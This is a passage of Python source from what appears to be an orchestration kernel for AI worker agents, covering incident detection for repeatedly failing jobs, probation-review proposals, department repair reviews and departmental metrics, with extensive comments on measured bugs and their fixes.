        # a run that ends without a valid result returns its stage to the board; a stage that keeps failing
        # means a broken harness, model or brief, which retrying alone never fixes
        # Grouped by the JOB and the stage, for the reason `backed_off` gives: a retry is a new
        # stage, so per-stage counts never reached the threshold and a broken command was silent.
        # The stage must still be OPEN, or the job must have given up on it: a stage that fails is
        # retried as a new stage, so by the time the job exhausts its attempts its stages are
        # `failed`, not `ready` — and a command that fails every night ended its work `failed` and
        # told nobody. A job that later SUCCEEDED is not counted: its failed stages are `failed`
        # but its work is `done`, so the second condition does not hold.
        #
        # AND THE COUNT IS WINDOWED AT THE LAST SUCCESS, because a cumulative counter read as
        # current state is the round-114 shape in a second place. Measured live 2026-11-24: this
        # query had NO time bound, so a work whose runs failed on 11-17 and every one since
        # SUCCEEDED still matched -- 21 of the 89 rows it would have opened or refreshed an
        # incident for are exactly that, because a `retry` leaves the earlier failures in `runs`
        # while the work moved on. An incident for a condition that ended six days ago is not
        # news; it is a report that costs a body a session to investigate and finds nothing.
        #
        # The anchor is the job's own last SUCCESS, not a wall clock: a job that has never
        # succeeded is counted in full (its first failures are its history), and one that has
        # succeeded is counted only from its last success forward.
        for r in self.wconn.execute(
                "SELECT w.id AS job_id, max(r.task_id) AS task_id, t.stage, count(*) AS n, max(r.employee_id) AS emp "
                "FROM runs r JOIN tasks t ON t.id=r.task_id JOIN tasks w ON w.id=t.parent_id "
                "WHERE r.status='failed' AND (t.status IN ('ready','claimed') OR w.status='failed') "
                # AND A JOB THAT HAS NOT RUN IN DAYS IS NOT FAILING NOW. The anchor above is the
                # job's own last success, and a job that has never succeeded anchors at '' -- which
                # the query reads as "count everything". MEASURED LIVE 2026-11-24: the five rows
                # this query returns are all works whose last run was on 11-15, nine days ago, and
                # one has NINE days of terminal history. Incidents kept opening for them on 11-23,
                # twelve of them, for a condition that ended when the work was closed.
                #
                # A bound on the anchor is not a substitute: the point of anchoring at the last
                # success is that a failure streak is measured from the last thing that WORKED, so
                # the also-necessary question is "is this job still running at all?" -- answered by
                # its newest run, whatever the status.
                "AND EXISTS (SELECT 1 FROM runs r3 JOIN tasks t3 ON t3.id=r3.task_id "
                "              WHERE t3.parent_id=t.parent_id AND r3.started_at > ?) "
                "AND r.started_at > (SELECT coalesce(max(r2.started_at), '') "
                "                    FROM runs r2 JOIN tasks t2 ON t2.id=r2.task_id "
                "                    WHERE t2.parent_id=t.parent_id AND r2.status='succeeded') "
                "GROUP BY t.parent_id, t.stage HAVING n >= CASE WHEN w.status='failed' THEN 2 ELSE ? END",
                # ORDER MATTERS AND I GOT IT WRONG FIRST. The SQL reads EXISTS(... r3.started_at
                # > ?) BEFORE the HAVING's `?`, so the params must be (floor, threshold) -- not
                # (threshold, floor). With them the other way round the integer 3 was compared
                # against a timestamp (always false) and the 3-day floor became the failure
                # threshold (never met), so this loop opened ZERO incidents for every input: the
                # silent version of the outage it exists to prevent. Caught because a guard
                # asserted the live path still fires, not merely that the stale one stopped.
                (_since_days(3),
                 int(h["run_failures_for_incident"]))).fetchall():
            # The title names the JOB, not the stage that failed: a retry is a new stage, so a
            # stage-named title opened a new incident on every attempt and the dedupe never
            # matched (measured live: 837 incident works from 86 titles, 411 of the instance's
            # 530 body sessions spent re-investigating one cause). The stage is still named in
            # the body of the incident, where the operator reads it.
            title = f"Incident: runs keep failing on {r['job_id']}"
            if self._incident_open(title):
                continue
            if self._inside_an_incident(r["task_id"]):
                continue
            i = self._incident(title, f"{r['n']} runs of the {r['stage']} stage {r['task_id']} ended without a valid "
                               f"result (last employee {r['emp']}). Read their driver.log files under "
                               f"{self.home.runtime_dir / 'runs'} and fix the harness, model or brief."
                               + self._failure_cause(r["task_id"]))
            if i:
                out.append(i)
        for sc in self.wconn.execute("SELECT * FROM schedules WHERE enabled=1 AND failure_streak>=?",
                                     (int(h["schedule_failures_for_incident"]),)).fetchall():
            r = self._incident(f"Incident: {self._schedule_name(sc['id'])} keeps failing",
                               f"{self._schedule_name(sc['id']).capitalize()} failed "
                               f"{sc['failure_streak']} times in a row. See "
                               f"{self.home.runtime_dir / 'dispatch.log'}.")
            if r:
                out.append(r)
        return out

    def _probation_reviews(self) -> list[dict]:
        days = int(self.config["cadence"]["probation_days"])
        cutoff = (datetime.now(timezone.utc) - timedelta(days=days)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
        out = []
        for r in self.wconn.execute("SELECT id FROM employees WHERE status='probation' AND hired_at<?", (cutoff,)):
            e = self.org.employee(r["id"])
            # A REJECTED CONFIRMATION IS AN ANSWER, NOT A GAP. `work.propose` is idempotent while
            # a proposal is PENDING, so the moment the head rejects one it stops matching and the
            # next tick proposes it again -- byte-identical, forever. MEASURED LIVE 2026-11-24:
            # **267 rejections of TWO employees** (134 for one, 133 for the other), the reviewers'
            # own notes reading "37th+ byte-identical resubmission" and "38th+". That is 267 body
            # sessions spent re-reading the same brief to reach the same verdict, and it is the
            # single largest producer of employee-side work on the estate.
            #
            # The rule is one query: if the newest proposal for this employee was REJECTED, the
            # head has spoken and the loop waits for a human to change the employee's status. A
            # rejection is a decision about a person, not a retryable failure.
            _prev = self.wconn.execute(
                "SELECT t.outcome FROM tasks t JOIN tasks w ON w.id=t.parent_id "
                "WHERE w.title=? AND t.stage='approve' AND t.status='done' "
                "ORDER BY t.decided_at DESC LIMIT 1",
                (f"Confirm {e['name']} ({e['id']}) after probation",)).fetchone()
            if _prev is not None and _prev["outcome"] == "reject":
                out.append({"probation_rejected": e["id"],
                            "note": (f"{e['name']}'s probation confirmation was rejected; the "
                                     f"loop does not re-ask. Set their status, or re-open the "
                                     f"question, when the record justifies it")})
                continue
            head = self.org.head_of(e["dept_id"])
            approver = approver_ref(head["id"]) if head and head["id"] != e["id"] else None
            if approver is None:
                ceo = self.org.ceo()
                approver = approver_ref(ceo["id"]) if ceo and ceo["id"] != e["id"] else CHAIR
            rec = self.org.review(e["id"])
            # (a) ACCEPTANCE CRITERIA. propose() defaults to a placeholder, so until
            #     this block existed every probation review arrived with an empty
            #     accept block. Measured 2026-11-24: 144 of 267 rejections read
            #     "ACCEPTANCE CRITERIA - MISSED ... the accept block is empty". The
            #     reviewer then fell back to the task text and read a CIRCULAR reason
            #     string as the criterion. A binding criterion is stated here so the
            #     judgement is about the record, not about what the kernel omitted.
            _accept = (
                "Approve ONLY if the measured record already justifies activation, "
                "judged on the numbers in the intent and on nothing else:\n"
                "  execution.results >= 1 (at least one executed work node)\n"
                "  execution.verified_ok >= 1 (verified by someone other than the employee)\n"
                "  planning.approved_first_try >= 1 (a plan the head accepted first time)\n"
                "Elapsed probation days are not evidence. A zero on any line, or a "
                "record that is merely partial, means reject -- and then pause or fire.\n"
                "The reason recorded on approval states what the record showed, and "
                "never cites this approval as its own evidence.")
            # (b) THE REASON MUST NOT CIRCULATE. The old string was
            #     "probation passed (approved proposal)" -- approval cited as the
            #     evidence for approval, which wrote an unsupported 'probation passed'
            #     into the HR record that later stages read as fact.
            _why = (
                f"probation record at review: "
                f"{rec['execution']['results']} executed results, "
                f"{rec['execution']['verified_ok']} verified ok, "
                f"{rec['planning']['approved_first_try']} plans approved first try"
            )
            a = self.work.propose(
                title=f"Confirm {e['name']} ({e['id']}) after probation",
                intent=f"{e['name']}, {e['title']}, has been on probation for over {days} days. Record: "
                       f"{json.dumps({k: rec[k] for k in ('execution', 'planning')})}. Approve to make them active; "
                       "reject and then pause or fire them if the record does not justify it.",
                steps=f"On approval the kernel sets {e['id']} to active.",
                acceptance=_accept,
                apply={"kind": "employee_status", "employee_id": e["id"], "status": "active",
                       "reason": _why},
                approver=approver, grade=1, task_class="staffing", dept=e["dept"], author="kernel")
            out.append({"probation_review": a["id"], "employee": e["id"]})
        return out

    def _note_once(self, entity: str, entity_id: str, note: str) -> bool:
        """Record `note` on an entity's trail unless that trail already ends with it.

        WHY A HELPER AND NOT AN INLINE CONDITION. The rule is one line, but it decides whether a
        fact is recorded at all, and a loop that writes on every heartbeat is exactly the shape
        that filled 40.7% of the live audit trail with one sentence. Extracted so it can be
        driven directly: the loop that needs it only runs for a department already out of bounds,
        which a test cannot arrange without fabricating metric breaches.

        Returns True when it wrote.
        """
        last = self.wconn.execute(
            "SELECT note FROM events WHERE entity=? AND entity_id=? ORDER BY seq DESC LIMIT 1",
            (entity, entity_id)).fetchone()
        if last is not None and str(last["note"] or "") == note:
            return False
        with write_txn(self.wconn):
            self.work._event(entity, entity_id, None, None, note, actor="kernel")
        return True

    def _department_retros(self) -> list[dict]:
        c = self.config["cadence"]
        out = []
        for d in self.org.depts():
            # Either stage drains this queue: `repair` is what the loop now opens, `retro` is what
            # it opened before 0032, and a department whose steward performs only one of them still
            # has an actuator.
            stewards = [e for e in self.org.employees(d["id"])
                        if "repair" in e["stages"] or "retro" in e["stages"]]
            props = self.work.messages(to_refs=[f"dept:{d['slug']}"], kind="proposal", unacked=True, limit=500)
            props = [m for m in props if m["to_ref"] == f"dept:{d['slug']}"]
            breaches = self._metric_breaches(d["slug"])
            if not stewards:
                # The sensor has no actuator in this department. `_metric_breaches` has exactly one
                # consumer, and this loop skipped every department where no employee performs the
                # `retro` stage: so a department whose only employee is a maker, or whose steward is
                # paused, could sit out of bounds forever while every surface read quiet. A breach
                # with no steward is an INCIDENT -- the path doctor's own findings take -- and the
                # department's own trail says so, which costs nothing.
                if breaches:
                    last = self.wconn.execute(
                        "SELECT id FROM tasks WHERE dept_id=? AND stage IS NULL ORDER BY created_at DESC LIMIT 1",
                        (d["id"],)).fetchone()
                    if last:
                        with write_txn(self.wconn):
                            self.work._event("task", last["id"], None, None,
                                             "out of bounds with no steward to review it: "
                                             + "; ".join(breaches)[:600], actor="kernel")
                    self._incident(f"Department out of bounds and no steward: {d['slug']}",
                                   "No employee in this department performs the retro stage, so a metric "
                                   "breach had no actuator: the sensor ran, the review was skipped, and "
                                   "nothing was opened. " + "; ".join(breaches))
                    out.append({"dept_repair": None, "dept": d["slug"], "proposals": len(props),
                                "breaches": breaches, "stewardless": True})
                continue
            if len(props) < int(c["dept_retro_min_proposals"]) and not breaches:
                continue
            last_row = self.wconn.execute("SELECT id, max(created_at) FROM tasks WHERE stage IS NULL "
                                          "AND task_class='repair' AND dept_id=?", (d["id"],)).fetchone()
            last = last_row[1] if last_row else None
            open_ = self.wconn.execute("SELECT 1 FROM tasks WHERE stage IS NULL AND task_class='repair' AND dept_id=? "
                                       "AND status='open'", (d["id"],)).fetchone()
            due = last is None or last < (datetime.now(timezone.utc) - timedelta(days=int(c["dept_retro_days"]))
                                          ).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
            # A breach MAKES the retro due. It used to bypass only the proposals gate, so after the
            # first retro a 100% rejection rate produced no second one for up to `dept_retro_days`
            # — the sensor was computed every two minutes and acted on never. The guard that covers
            # this (`test_a_rate_past_its_bound_makes_a_department_retro_due`) never had a prior
            # retro in its fixture, so `last is None → due=True` masked it.
            #
            # It must not bypass the CLOCK either. A breach that persists would then open a retro
            # on every tick, and a retro is work with a body behind it — the loop would spend the
            # very tokens the discipline exists to save. So the breach path has its own, much
            # shorter cadence: a department out of bounds is reviewed within the day, not in seven,
            # and not on every heartbeat either.
            # A review is opened by NEW evidence: what has happened since the department's LAST
            # review. Measured 2026-11-13: the breach was read over the whole thirty-day window,
            # so a department that had been reviewed and had not moved was reviewed AGAIN, every
            # day, for a month -- thirty retros, ~5.2M tokens, and every one of them saying the
            # same thing. The review asks "what changed?"; nothing changed, so the kernel says
            # so (an event, which costs nothing) instead of buying a body to say it again.
            # The DISPLAY still shows the thirty-day breach -- the department IS out of bounds;
            # what has not happened is NEW evidence, and the two are different facts.
            new_evidence = self._metric_breaches(d["slug"], since=last) if last else breaches
            breach_due = bool(new_evidence) and (
                last is None or last < (datetime.now(timezone.utc) - timedelta(
                    days=int(c["dept_retro_breach_days"]))).strftime("%Y-%m-%dT%H:%M:%S.%fZ"))
            if breaches and not new_evidence and last_row and last_row[0]:
                # Still out of bounds, nothing new since the review: say so on the review's own
                # trail, which is free, and do not buy a body to say it again.
                #
                # ONCE PER REVIEW, NOT ONCE PER TICK. The comment above calls an event "free", and
                # one event is -- but this branch runs on EVERY heartbeat, so a department that
                # stays out of bounds with nothing new appends the same sentence every two minutes
                # forever. MEASURED LIVE 2026-11-24: **17,139 of the audit trail's 42,145 events
                # (40.7%) were this one line**, 4,765 of them on a single review. The hash chain
                # itself stays valid, so nothing breaks -- but an auditor reading a review's trail
                # reads four thousand copies of one sentence, and every `events(entity_id=...)`
                # query for that task pays for it. A statement repeated without change is not a
                # record, it is noise, and the trail's value is that a reader can trust what is in
                # it.
                #
                # The guard is the review's OWN last event: if it already carries this sentence,
                # the fact has been recorded and the next tick has nothing to add.
                self._note_once(
                    "task", last_row[0],
                    "still out of bounds, and nothing new since this review: "
                    + "; ".join(breaches)[:600])
            if open_ or not (due or len(props) >= 5 or breach_due):
                continue
            with write_txn(self.wconn):
                # G0's effector: a department out of bounds is a DEFICIENCY to remediate, so it
                # joins the evolution branch's `repair` queue, not the immune branch's `retro`.
                # The method and its config keys keep the `retro` spelling -- renaming a config key
                # breaks every live instance's holon.toml, which is a worse debt than a stale word.
                w = self.work._add_work(f"Department repair: {d['slug']} {now()[:10]}",
                                        f"Review {len(props)} pending proposals and the department's numbers, "
                                        "which are in your brief; turn what should change into actions."
                                        + "".join(f"\nOut of bounds: {b}." for b in breaches),
                                        dept=d["id"], source="kernel", requested_by="kernel", task_class="repair",
                                        expand=False)
                self.work._add_stage(w, "repair", [])
            out.append({"dept_repair": w["id"], "dept": d["slug"], "proposals": len(props), "breaches": breaches})
        return out

    def _metric_breaches(self, dept: str, since: str | None = None) -> list[str]:
        """The department's rates past their [metrics] bounds, over enough samples to mean something.

        `since` narrows the window -- the retro loop asks for what has happened since the
        department's LAST review, so a review is opened by NEW evidence and not by a breach that
        has already been reviewed and not acted on.

        A bound may only name a real metric. `load_config` merges any key from `holon.toml`
        without validating it, and `holon lint` only warns on an unknown one — so a name that is
        not a metric used to raise `KeyError` here and kill the heartbeat. A dead heartbeat means
        no dispatch, no retros, no incidents and no backup, over one plausible config line.
        """
        c, m = self.config["metrics"], self.metrics(dept, since=since)
        out = []
        for key, bound in c.items():
            name, _, side = key.rpartition("_")
            if side not in ("min", "max"):
                continue
            metric = m.get(name)
            if not isinstance(metric, dict) or "value" not in metric or "n" not in metric:
                continue
            if metric["value"] is None or metric["n"] < int(c["min_samples"]):
                continue
            # A rate's own maximum (1.0) is unreachable and so is off by itself — which is why
            # `agent_share_max` defaults to 1.0. For a bound that is NOT a rate, `0` is the
            # repo's "no cap" value (as in [budget]) — but ONLY for the key that documents it.
            # It used to be off for every `_max`, which silently redefined the four rate bounds
            # that came first: `rejection_rate_max = 0` is the real bound "no rejections
            # allowed", and it read as "no bound at all".
            if side == "max" and bound == 0 and key in METRIC_ZERO_IS_OFF:
                continue
            v = metric["value"]
            if v < bound if side == "min" else v > bound:
                counter = metric.get("counter")
                paired = f" (its counter-metric {counter} is {m[counter]['value']})" if counter in m else ""
                # The task class is what a steward needs to draft the command that replaces the
                # repetition, so the breach says which class it is.
                cls = f" in {metric['task_class']}" if metric.get("task_class") else ""
                out.append(f"{name}{cls} {v} is {'below' if side == 'min' else 'above'} {bound} over "
                           f"{metric['n']}{paired}")
        return out

    # ── sensors for the loops: what stewards, heads and the Chair steer by ──
    def metrics(self, dept: str | None = None, days: int = 30, since: str | None = None,
                until: str | None = None) -> dict:
        """Each metric names the counter-metric that would show the cost of improving it, and a
        breach prints both — so the reader sees the number and the cost together. The pairing is
        a label, not a gate: nothing here stops a department trading one metric for another.

        `since` is the window's start, when the caller has one that is not "days ago" -- the
        retro loop asks for the evidence since the department's LAST review, which is a different
        question from "the last thirty days".

        `until` is the window's END, and it exists for one caller: the Assay. Fitness BEFORE a
        variation and fitness AFTER it are two windows, and without an end every "before" reading
        silently included the experiment it was supposed to precede -- the change would have been
        measured as its own baseline. The Assay is the only caller that passes it, and it passes
        both ends, so nothing here decided a window on its behalf."""
        since = since or (datetime.now(timezone.utc) - timedelta(days=days)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
        dept_id = self.org.dept(dept)["id"] if dept else None
        where, args = "t.created_at>?", [since]
        if dept_id:
            where += " AND t.dept_id=?"
            args.append(dept_id)
        if until:
            where += " AND t.created_at<=?"
            args.append(until)
        q = lambda sql, extra=(): self.wconn.execute(sql.format(where=where), [*args, *extra]).fetchone()  # noqa: E731
        verifies = q("SELECT count(*), sum(t.outcome='pass') FROM tasks t WHERE t.stage='verify' AND t.status='done' "
                     "AND {where}")
        first = q("SELECT count(*), sum((SELECT max(e.attempt) FROM tasks e WHERE e.parent_id=t.parent_id "
                  "AND e.stage='execute')=1) FROM tasks t WHERE t.stage='verify' AND t.outcome='pass' AND {where}")
        execs = q("SELECT count(DISTINCT t.parent_id), sum(t.attempt>1) FROM tasks t WHERE t.stage='execute' AND {where}")
        gates = q("SELECT count(*), avg((julianday(t.decided_at)-julianday(t.created_at))*24), "
                  "sum(t.outcome='reject') FROM tasks t WHERE t.stage='approve' AND t.decided_at IS NOT NULL AND {where}")
        backlog = q("SELECT count(*), min(t.created_at) FROM tasks t WHERE t.stage IS NOT NULL AND t.status='ready' "
                    "AND {where}")
        cost = q("SELECT sum(r.cost), sum(coalesce(r.tokens_in,0)+coalesce(r.tokens_out,0)) FROM runs r JOIN tasks t "
                 "ON t.id=r.task_id WHERE {where}")
        # How many of those runs carry a price at all. A department where every run is unpriced has
        # a BLIND sensor, and the metric that scores the whole token-less discipline read 0.0 on
        # the live instance (2026-11-13: 0 of 530 runs priced) -- a number that reads as "free" and
        # means "unmeasured". So: no sample when nothing is priced, and the count of unpriced runs
        # beside it. `unpriced_runs` is the honest denominator's other half.
        priced = q("SELECT count(*), sum(r.cost IS NOT NULL) FROM runs r JOIN tasks t ON t.id=r.task_id "
                   "WHERE {where}")
        verified = q("SELECT count(*) FROM outputs o JOIN tasks t ON t.id=o.task_id WHERE o.verified=1 AND {where}")[0]
        # The denominator of the cost metric is the results the department produced that it can
        # stand behind: a BODY's result once a verifier verified it, and a SCRIPT's result once its
        # checks passed (the token-less lane never wakes a verifier, so `verified` stays NULL for
        # it -- and a script that breached closes failed, so it is not counted either).
        # Measured 2026-11-13: counting only `verified=1` made a department whose work had moved
        # to the script lane read `None` (0 results), and adding five script works to a department
        # left the metric at exactly $1.00 -- the number the whole discipline exists to move was
        # blind to the automation it exists to produce.
        script_results = q("SELECT count(*) FROM tasks t WHERE t.stage='execute' AND t.status='done' "
                           "AND t.outcome='success' AND t.lane='script' AND {where}")[0]
        results = verified + script_results
        judged = q("SELECT count(*), sum(v.outcome='pass') FROM events e JOIN tasks t ON t.id=e.entity_id JOIN tasks v "
                   "ON v.parent_id=t.id AND v.stage='verify' AND v.status='done' WHERE e.entity='task' AND "
                   "e.note LIKE 'rubric pass%' AND {where}")
        # ONE pass over the department's work, grouped by lane and by task class: the lane mix and
        # the most frequent body-waking kind of job are the same rows read two ways. Two scans
        # cost +12.8% per department per heartbeat, and `_department_retros` runs this for every
        # department on every tick.
        #
        # An operation's firings are EXCLUDED from the repetition count. They share the
        # operation's task class by construction, so an hourly operation looks like 24 repeats a
        # day — and the answer to an operation that fires all day is to move ITS lane to script,
        # which the lane rules already decide, not to open a retro about it every day.
        #
        # The KERNEL's own work is excluded for the same reason, and it is the larger leak: an
        # incident work carries the task class of the job it is investigating, so the loop that
        # exists to detect repetition was charged with its own repetition. Measured live
        # (2026-11-13): `repeat_count` read 845 and the class it named was `incident` — the
        # kernel's own machinery, and the one class a steward must never be told to automate.
        ad_hoc = ("CASE WHEN t.source IN ('schedule','kernel') THEN NULL ELSE t.task_class END")
        lanes, repeats = {}, {}
        for lane, cls, c in self.wconn.execute(
                f"SELECT t.lane, {ad_hoc}, count(*) FROM tasks t WHERE t.stage IS NULL AND {where} "
                f"GROUP BY t.lane, {ad_hoc}", args):
            lanes[lane] = lanes.get(lane, 0) + c
            if cls is not None and lane in ("fast", "full"):
                repeats[cls] = repeats.get(cls, 0) + c
        # The most frequent body-waking kind of job, and how many times it was done. A rate would
        # be wrong here: "results per body" reads a small team as repetitive and a big one as
        # varied, when the question is whether the SAME KIND of job keeps coming back. The tie is
        # broken by name, so the number does not wobble between two equally busy classes.
        top_class = max(repeats.items(), key=lambda kv: (kv[1], kv[0])) if repeats else None
        woken = lanes.get("fast", 0) + lanes.get("full", 0)
        cycle = {r[0]: round(r[1], 2) for r in self.wconn.execute(
            "SELECT t.stage, avg((julianday(r.ended_at)-julianday(r.started_at))*24) FROM runs r JOIN tasks t "
            f"ON t.id=r.task_id WHERE r.status='succeeded' AND {where} GROUP BY t.stage", args) if r[1] is not None}
        terrain = self.memory.conn.execute(
            "SELECT count(*), sum(uses>0) FROM items WHERE provenance LIKE 'terrain:%' AND superseded_by IS NULL"
            + (" AND scope=?" if dept else ""), ([f"dept:{dept}"] if dept else [])).fetchone()
        ratio = lambda a, b: round(a / b, 3) if b else None  # noqa: E731
        backlog_age_h = None
        if backlog[1]:
            backlog_age_h = round((datetime.now(timezone.utc) - datetime.strptime(
                backlog[1], "%Y-%m-%dT%H:%M:%S.%fZ").replace(tzinfo=timezone.utc)).total_seconds() / 3600, 1)
        return {
            "dept": dept or "(organization)", "days": days,
            "budget": {**self.budget(dept), **self.budget_usage(dept_id)} if dept_id else None,
            "first_pass_rate": {"value": ratio(first[1] or 0, first[0]), "n": first[0], "counter": "verify_pass_rate"},
            "verify_pass_rate": {"value": ratio(verifies[1] or 0, verifies[0]), "n": verifies[0],
                                 "counter": "rework_rate"},
            "rework_rate": {"value": ratio(execs[1] or 0, execs[0]), "n": execs[0], "counter": "first_pass_rate"},
            "gate_latency_h": {"value": round(gates[1], 2) if gates[1] is not None else None,
                               "n": gates[0], "counter": "rejection_rate"},
            "rejection_rate": {"value": ratio(gates[2] or 0, gates[0]), "n": gates[0], "counter": "gate_latency_h"},
            "cycle_time_h_by_stage": cycle,
            "backlog": {"ready_stages": backlog[0], "oldest_age_h": backlog_age_h},
            "research_reuse": {"value": ratio(terrain[1] or 0, terrain[0]), "n": terrain[0],
                               "counter": "first_pass_rate"},
            "cost_per_verified_result": {"value": ratio(cost[0] or 0, results) if (priced[1] or 0) else None,
                                         "tokens": cost[1] or 0,
                                         "n": results if (priced[1] or 0) else 0,
                                         "unpriced_runs": (priced[0] or 0) - (priced[1] or 0),
                                         "counter": "verify_pass_rate"},
            # of results the rubric judge passed that a verifier also checked, the share the verifier passed
            "rubric_agreement": {"value": ratio(judged[1] or 0, judged[0]), "n": judged[0],
                                 "counter": "verify_pass_rate"},
            "work_by_lane": lanes,
            # The token economy, measured. `agent_share` is the share of the department's work in
            # a body-waking lane. The kernel does NOT default to the cheapest lane — ordinary work
            # starts in `full` (work.py: `_add_work(..., lane="full")`), because the kernel will not
            # guess that a piece of work is deterministic; the cheapest lane has to be asked for.
            # `repeat_count` is how many times the department did its single most frequent
            # body-waking kind of job — that repetition is the signal that the job is a command,
            # not a judgement. Both name `first_pass_rate` as the metric that would show the
            # quality cost; the pairing is a label the breach prints, not a gate.
            "agent_share": {"value": ratio(woken, sum(lanes.values())),
                            "n": sum(lanes.values()), "counter": "first_pass_rate"},
            "repeat_count": {"value": top_class[1] if top_class else 0, "n": woken,
                             "task_class": top_class[0] if top_class else None,
                             "counter": "first_pass_rate"},
        }
